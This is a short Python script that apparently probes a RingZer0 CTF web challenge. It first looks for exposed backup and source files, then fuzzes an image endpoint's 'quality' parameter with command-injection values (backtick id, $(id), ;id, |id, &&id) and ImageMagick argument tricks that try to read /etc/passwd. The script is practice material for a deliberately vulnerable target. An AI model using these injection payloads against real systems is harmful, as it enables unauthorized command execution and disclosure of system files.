#!/usr/bin/env python3
import hashlib
import re
from urllib.parse import quote

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327"

paths = [
    "/getimage.php",
    "/getimage.php~",
    "/getimage.php.bak",
    "/getimage.phps",
    "/index.php",
    "/index.php~",
    "/index.php.bak",
    "/robots.txt",
]

qualities = [
    "75 -verbose",
    "75%20-verbose",
    "75\n",
    "75\t",
    "75%0a",
    "75`id`",
    "$(id)",
    "75|id",
    "75&&id",
    "75;id",
    "-verbose",
    "@-/etc/passwd",
    "75 -write info:-",
]

print("## paths")
for path in paths:
    try:
        r = requests.get(ROOT + path, timeout=8)
        textish = re.sub(rb"[^ -~\n\r\t]", b".", r.content[:240]).decode("latin1", "replace").replace("\n", "\\n")
        print(path, r.status_code, r.headers.get("content-type"), len(r.content), hashlib.sha256(r.content).hexdigest()[:16], textish)
    except Exception as e:
        print(path, "ERR", type(e).__name__, e)

print("## quality")
for q in qualities:
    url = ROOT + "/getimage.php?id=1&quality=" + quote(q, safe="%")
    try:
        r = requests.get(url, timeout=8)
        textish = re.sub(rb"[^ -~\n\r\t]", b".", r.content[:240]).decode("latin1", "replace").replace("\n", "\\n")
        print(repr(q), r.status_code, r.headers.get("content-type"), len(r.content), hashlib.sha256(r.content).hexdigest()[:16], textish)
    except Exception as e:
        print(repr(q), "ERR", type(e).__name__, e)
